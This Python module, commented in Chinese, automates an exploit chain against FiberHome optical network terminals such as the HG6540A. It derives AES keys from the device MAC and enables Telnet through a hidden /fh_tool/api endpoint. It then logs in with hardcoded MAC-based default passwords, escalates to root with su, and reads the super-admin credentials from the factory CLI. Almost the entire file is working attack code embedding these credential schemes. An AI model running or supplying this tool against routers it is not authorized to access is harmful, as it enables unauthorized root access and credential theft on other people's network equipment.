# -*- coding: utf-8 -*-
"""烽火 `/fh_tool/api` 协议：加密 API 开 Telnet，再经 Telnet 工厂 CLI 取超管凭据。

适用：HG6540A（HW V4.3.1 / SW HG6540A_4.31.M5000_JS_202402）等暴露
`/fh_tool/api` 的烽火 ONT。接口与 `fh_tool-cli` 一致。

流程：
  1. 用设备 MAC 派生 AES-128 key/iv（见 `derive_key_iv`），POST `/fh_tool/api`：
       {"index": "1", "func": "TelnetEnable", "telnet": "1"}
     请求体是 PKCS7 填充的 AES-CBC 密文（Base64）；响应可能是明文 JSON，
     也可能是同样加密的 Base64 文本。
  2. Telnet 登录：
       telnetadmin / FH-nE7jA%5m<MAC 后六位>   （HG6540A 普通用户）
       admin       / Fh@<MAC 后六位>          （部分固件）
  3. `su` 提权到 root shell，密码 `Fh@<MAC 后六位>`。
  4. `load_cli factory` → `show admin_name` / `show admin_pwd`。

注意：开启 Telnet 会写入设备运行时状态；读取超管口令后会关闭 Telnet 连接。
"""

import base64
import binascii
import hashlib
import json
import re
import socket
import time

from cryptography.hazmat.primitives import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

from .core import Http, Telnet, log

API_PATH = "/fh_tool/api"
# 只允许已知的 fh_tool 方法，避免调用方误传入恢复出厂等危险动作
SUPPORTED_FUNCS = ("GetDevInfo", "GetTelnetInfo", "TelnetEnable")
_TELNET_PASSWORD_PREFIX = "FH-nE7jA%5m"
_SU_PASSWORD_PREFIX = "Fh@"


def normalize_mac(mac):
    """接受 AA:BB:CC:DD:EE:FF / aa-bb-... / 无分隔，统一成大写 12 位。"""
    hexonly = re.sub(r"[^0-9A-Fa-f]", "", mac or "")
    if len(hexonly) != 12:
        raise ValueError("MAC 需要 12 位十六进制，收到 %r" % mac)
    return hexonly.upper()


def _offset_mac(mac, delta):
    """在 MAC 最后一个字节上做偏移，得到同设备相邻接口的 MAC。"""
    base = normalize_mac(mac)
    value = (int(base[-2:], 16) + delta) % 256
    return base[:-2] + "%02X" % value


def derive_key_iv(mac):
    """由 MAC 派生 /fh_tool/api 的 AES-128 key 与 iv（各 16 字节 ASCII）。"""
    hexonly = normalize_mac(mac)
    digest = hashlib.sha256(hexonly.encode("ascii")).hexdigest()
    key = "".join(digest[2 * i + 2] for i in range(16)).encode("ascii")
    iv = "".join(digest[3 * i + 3] for i in range(16)).encode("ascii")
    return key, iv


def encrypt_payload(mac, payload):
    """把 JSON payload 打包成 AES-CBC/PKCS7 的 Base64 请求体。"""
    key, iv = derive_key_iv(mac)
    plaintext = json.dumps(payload, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
    padder = padding.PKCS7(algorithms.AES.block_size).padder()
    padded = padder.update(plaintext) + padder.finalize()
    encryptor = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    ciphertext = encryptor.update(padded) + encryptor.finalize()
    return base64.b64encode(ciphertext).decode("ascii")


def decrypt_payload(mac, body):
    """解密响应；设备也可能直接返回明文 JSON。"""
    if isinstance(body, bytes):
        text = body.decode("utf-8", "replace").strip().lstrip("\ufeff")
    else:
        text = (body or "").strip().lstrip("\ufeff")
    if text[:1] in ("{", "["):
        try:
            return json.loads(text)
        except ValueError as exc:
            raise ValueError("响应看起来是 JSON，但解析失败") from exc

    try:
        raw = base64.b64decode(text, validate=True)
    except (ValueError, binascii.Error) as exc:
        raise ValueError("响应既不是 JSON，也不是合法 Base64") from exc
    if not raw or len(raw) % 16:
        raise ValueError("AES 密文长度无效（%d 字节）" % len(raw))

    key, iv = derive_key_iv(mac)
    decryptor = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    padded = decryptor.update(raw) + decryptor.finalize()
    unpadder = padding.PKCS7(algorithms.AES.block_size).unpadder()
    plaintext = unpadder.update(padded) + unpadder.finalize()
    try:
        return json.loads(plaintext.decode("utf-8"))
    except (UnicodeDecodeError, ValueError) as exc:
        raise ValueError("响应解密后不是合法 JSON") from exc


def api_payload(func, params=None, index="1"):
    """构造 /fh_tool/api 请求体；未知方法直接拒绝。"""
    if func not in SUPPORTED_FUNCS:
        raise ValueError("不支持的 /fh_tool/api 方法：%r" % (func,))
    payload = {"index": str(index), "func": func}
    if params:
        payload.update(params)
    return payload


class FHTool:
    """`/fh_tool/api` 客户端 + 烽火 Telnet 工厂模式取超管凭据。"""

    def __init__(self, host, port=8080, timeout=8, telnet_port=23):
        base = "http://%s" % host if port in (80, None) else "http://%s:%d" % (host, port)
        self.host = host
        self.port = port
        self.timeout = timeout
        self.telnet_port = telnet_port
        self.http = Http(base, timeout)
        self.telnet_user = ""

    # ── /fh_tool/api ──
    def call(self, mac, func, params=None, index="1"):
        """调用 fh_tool API，返回 (响应 dict, HTTP 状态码)。"""
        payload = api_payload(func, params, index)
        encrypted = encrypt_payload(mac, payload)
        try:
            body, status = self.http.post(API_PATH, encrypted, raw=True, ctype="text/plain")
        except Exception as e:
            log("WARN", "POST %s %s 请求失败：%s" % (API_PATH, func, e))
            return {}, 0
        if status != 200:
            log("WARN", "%s %s → HTTP %d" % (API_PATH, func, status))
            return {}, status
        try:
            data = decrypt_payload(mac, body)
        except Exception as e:
            log("WARN", "%s %s 响应解密失败：%s" % (API_PATH, func, e))
            return {}, status
        if not isinstance(data, dict):
            log("WARN", "%s %s 响应不是 JSON 对象" % (API_PATH, func))
            return {}, status
        return data, status

    def get_dev_info(self, mac):
        """只读读取设备信息（可能含敏感字段，调用方自行决定是否输出）。"""
        data, _status = self.call(mac, "GetDevInfo")
        return data

    def get_telnet_info(self, mac):
        """只读查询 Telnet 状态。"""
        data, _status = self.call(mac, "GetTelnetInfo")
        return data

    def fingerprint(self, mac):
        """用只读 GetTelnetInfo 探测 /fh_tool/api 是否可用。"""
        data, status = self.call(mac, "GetTelnetInfo")
        hit = status == 200 and bool(data)
        if hit:
            log("PROBE", "烽火 /fh_tool/api 可用（GetTelnetInfo 有响应）")
        return hit, data

    def enable_telnet(self, mac):
        """调用 TelnetEnable；返回是否成功（响应 result 必须为 0）。"""
        base = normalize_mac(mac)
        data, _status = self.call(base, "TelnetEnable", {"telnet": "1"})
        if not data:
            return False
        result = data.get("result")
        if result in (0, "0"):
            log("HTTP", "%s TelnetEnable → result=0" % API_PATH)
            return True
        log("WARN", "%s TelnetEnable 未成功：result=%r" % (API_PATH, result))
        return False

    # ── Telnet ──
    def _port_open(self, port=None, timeout=1.0):
        try:
            s = socket.create_connection((self.host, port or self.telnet_port), timeout=timeout)
            s.close()
            return True
        except OSError:
            return False

    def wait_telnet(
        self,
        timeout=None,
        poll=0.25,
    ):
        """等 Telnet 端口开始监听；超时返回 False。"""
        deadline = time.time() + (self.timeout if timeout is None else timeout)
        while time.time() < deadline:
            if self._port_open(timeout=min(1.0, max(0.1, deadline - time.time()))):
                return True
            time.sleep(poll)
        return self._port_open(timeout=0.5) if self.timeout > 0 else False

    @staticmethod
    def default_password(mac):
        return "Fh@" + normalize_mac(mac)[-6:]

    @staticmethod
    def telnet_password(mac):
        return _TELNET_PASSWORD_PREFIX + normalize_mac(mac)[-6:]

    @staticmethod
    def su_password(mac):
        return _SU_PASSWORD_PREFIX + normalize_mac(mac)[-6:]

    def _login_session(self, tn, user, password):
        """在已连接的 Telnet 会话上登录，返回 ok / auth / not_ready / io_error。"""
        prompt = tn.read_until_any(["login:", "Login:"], timeout=self.timeout)
        if not prompt:
            return "io_error" if getattr(tn, "closed", False) else "not_ready"
        tn.buf = ""
        try:
            tn.send(user)
            got = tn.read_until_any(["assword:", "incorrect", "Login:"], timeout=self.timeout)
        except OSError:
            return "io_error"
        if got != "assword:":
            return "auth" if got else "not_ready"
        tn.buf = ""
        try:
            tn.send(password)
            got = tn.read_until_any(["/ #", "$", "#", "incorrect", "Login:"], timeout=self.timeout)
        except OSError:
            return "io_error"
        if got in ("/ #", "#", "$"):
            return "ok"
        return "auth" if got else "not_ready"

    def login(self, mac, attempts=3, retry_delay=0.8):
        """用默认凭据登录 Telnet；成功返回 Telnet 对象并记录 self.telnet_user。

        连接被拒/刚开启后 telnetd 尚未就绪时重试，避免调试暂停才能连上的竞态。
        """
        base = normalize_mac(mac)
        credentials = []
        for candidate in (base, _offset_mac(base, -1)):
            for user, password in (
                ("telnetadmin", self.telnet_password(candidate)),
                ("admin", self.default_password(candidate)),
            ):
                credential = (user, password)
                if credential not in credentials:
                    credentials.append(credential)
        for user, password in credentials:
            for attempt in range(attempts):
                try:
                    tn = Telnet(self.host, self.telnet_port, timeout=self.timeout)
                except ConnectionRefusedError:
                    log("WARN", "Telnet 端口 %d 未开放" % self.telnet_port)
                    return None
                except OSError as e:
                    if attempt + 1 < attempts:
                        log("DEBUG", "Telnet 连接失败（%s），重试…" % e)
                        time.sleep(retry_delay)
                        continue
                    log("WARN", "Telnet 连接失败：%s" % e)
                    return None
                status = self._login_session(tn, user, password)
                if status == "ok":
                    self.telnet_user = user
                    tn._fhtool_telnetadmin = user == "telnetadmin"
                    log("AUTH", "Telnet %s 登录成功" % user)
                    return tn
                tn.close()
                if status == "auth":
                    log("WARN", "Telnet 默认凭据被拒（%s）" % user)
                    break
                if attempt + 1 < attempts:
                    log("WARN", "Telnet 会话未就绪（%s），重试…" % status)
                    time.sleep(retry_delay)
                    continue
                log("WARN", "Telnet 会话未就绪（%s），放弃" % status)
        return None

    def su_root(self, tn, mac, timeout=None):
        """telnetadmin 登录后 `su` 到 root shell。"""
        timeout = self.timeout if timeout is None else timeout
        tn.buf = ""
        tn.send("su")
        prompt = tn.read_until_any(["Password:", "assword:"], timeout=timeout)
        if not prompt:
            log("WARN", "su 未出现 Password 提示（当前回显：%r）" % tn.buf[-80:])
            return False
        tn.buf = ""
        tn.send(self.su_password(mac))
        got = tn.read_until_any(["#", "incorrect", "denied", "failure", "fail"], timeout=timeout)
        if got == "#" or "#" in tn.buf:
            log("AUTH", "su 提权成功（root shell）")
            tn.buf = ""
            return True
        log("WARN", "su 提权失败（%s）" % (got or "超时"))
        return False

    def enter_factory(self, tn, timeout=1.5):
        """进入工厂 CLI（Config\\factorydir#）。"""
        tn.buf = ""
        tn.send("load_cli factory")
        out = tn.read_for(timeout)
        if "unknown command" in out.lower() or "not found" in out.lower():
            log("WARN", "load_cli factory 执行失败：%s" % out.strip()[-120:])
            return False
        tn.buf = ""
        return True

    @staticmethod
    def _query(tn, cmd, timeout=1.5):
        """执行 show 类命令并取回显值。

        实机回显形如 `Success! admin_name=telecomadmin`，部分固件可能用冒号
        或只回一行纯值；命令回显与提示符行都跳过。
        """
        tn.buf = ""
        tn.send(cmd)
        out = tn.read_for(timeout)
        last = ""
        for raw in out.splitlines():
            s = raw.strip()
            if not s or cmd in s:
                continue
            if s.endswith("#") or s.endswith(">") or s.endswith("$"):
                continue
            last = s
        if not last:
            return ""
        low = last.lower()
        if last.startswith("%") or "unknown command" in low:
            return ""
        m = re.search(r"[:=]\s*(\S+)", last)
        if m:
            return m.group(1)
        return last.split()[0]

    def read_super_credentials(self, tn):
        """工厂模式下读取 `show admin_name` 与 `show admin_pwd`。"""
        name = self._query(tn, "show admin_name")
        pwd = self._query(tn, "show admin_pwd")
        if pwd:
            log("DATA", "已读取超管凭据")
        else:
            log("WARN", "未能读取 admin_pwd，可能固件不支持 factory 模式")
        return name, pwd

    def run(self, mac, enable_telnet=True):
        """完整流程：开 Telnet → 登录 → su → 工厂模式 → 读取超管账号密码。

        返回 dict：{ok, reason?, admin_name, admin_user, admin_pwd,
        telnet_user}；失败时 ok=False 并带 reason。
        """
        base = normalize_mac(mac)
        log("INFO", "烽火 /fh_tool/api 流程  目标 %s:%d  MAC=%s" % (self.host, self.port, base))
        result = {
            "ok": False,
            "mac": base,
            "telnet_user": "",
            "admin_name": "",
            "admin_user": "",
            "admin_pwd": "",
        }

        if enable_telnet:
            # 不先用 TCP connect 探测 23 端口：部分烽火 telnetd 单会话/清理慢，
            # 探测连接会占住会话，导致紧接着的真实登录无 login 提示并被断开。
            if not self.enable_telnet(base):
                result["reason"] = "enable_telnet_failed"
                return result
            time.sleep(0.3)
        else:
            log("INFO", "跳过 TelnetEnable，直接尝试连接 Telnet")

        tn = None
        try:
            tn = self.login(base)
            if not tn:
                result["reason"] = "telnet_login_failed"
                return result
            result["telnet_user"] = self.telnet_user

            if self.telnet_user == "telnetadmin":
                if not self.su_root(tn, base):
                    log("WARN", "su 提权失败，仍尝试进入工厂模式")
            if not self.enter_factory(tn):
                result["reason"] = "factory_mode_failed"
                return result

            name, pwd = self.read_super_credentials(tn)
            if not pwd:
                result["reason"] = "admin_password_not_found"
                return result
            admin_user = name or "telecomadmin"
            result.update(
                {
                    "ok": True,
                    "admin_name": name,
                    "admin_user": admin_user,
                    "admin_pwd": pwd,
                }
            )
            return result
        except Exception as e:
            result["reason"] = "telnet_error: %s" % e
            log("WARN", "Telnet 流程异常：%s" % e)
            return result
        finally:
            if tn is not None:
                try:
                    tn.close()
                except Exception:
                    pass


def probe_fhtool(host, mac=None, port=8080, timeout=5):
    """轻量探测 /fh_tool/api 平台。

    有 MAC 时发只读 GetTelnetInfo；未给 MAC 时退化为检查 8080 的
    `/js/aes.js` 是否含烽火前端加密函数 `fhencrypt` / `g_dev_brmd`。
    """
    try:
        if mac:
            dev = FHTool(host, port, timeout)
            hit, _data = dev.fingerprint(mac)
            return hit
        base = "http://%s" % host if port in (80, None) else "http://%s:%d" % (host, port)
        body, status = Http(base, timeout).get("/js/aes.js")
        low = (body or "").lower()
        return status == 200 and ("fhencrypt" in low or "g_dev_brmd" in low)
    except Exception:
        return False
